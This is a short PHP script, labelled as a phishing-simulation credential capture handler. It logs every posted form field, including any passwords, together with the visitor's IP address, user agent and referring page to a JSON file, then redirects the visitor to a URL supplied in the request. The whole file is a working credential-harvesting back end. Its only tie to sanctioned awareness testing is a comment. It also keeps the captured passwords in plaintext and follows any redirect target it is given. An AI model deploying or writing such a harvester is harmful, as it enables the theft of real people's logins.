<?php
// Credential capture handler for phishing simulation
// Logs captured credentials with timestamp and source page
$data = [
    'timestamp' => date('Y-m-d H:i:s'),
    'ip' => $_SERVER['REMOTE_ADDR'],
    'user_agent' => $_SERVER['HTTP_USER_AGENT'] ?? '',
    'source' => $_SERVER['HTTP_REFERER'] ?? 'unknown',
    'fields' => $_POST
];

$logFile = __DIR__ . '/captured.json';
$existing = file_exists($logFile) ? json_decode(file_get_contents($logFile), true) : [];
if (!is_array($existing)) $existing = [];
$existing[] = $data;
file_put_contents($logFile, json_encode($existing, JSON_PRETTY_PRINT));

// Redirect to legitimate site
$redirect = $_POST['_redirect'] ?? 'https://www.google.com';
header('Location: ' . $redirect);
exit();
?>
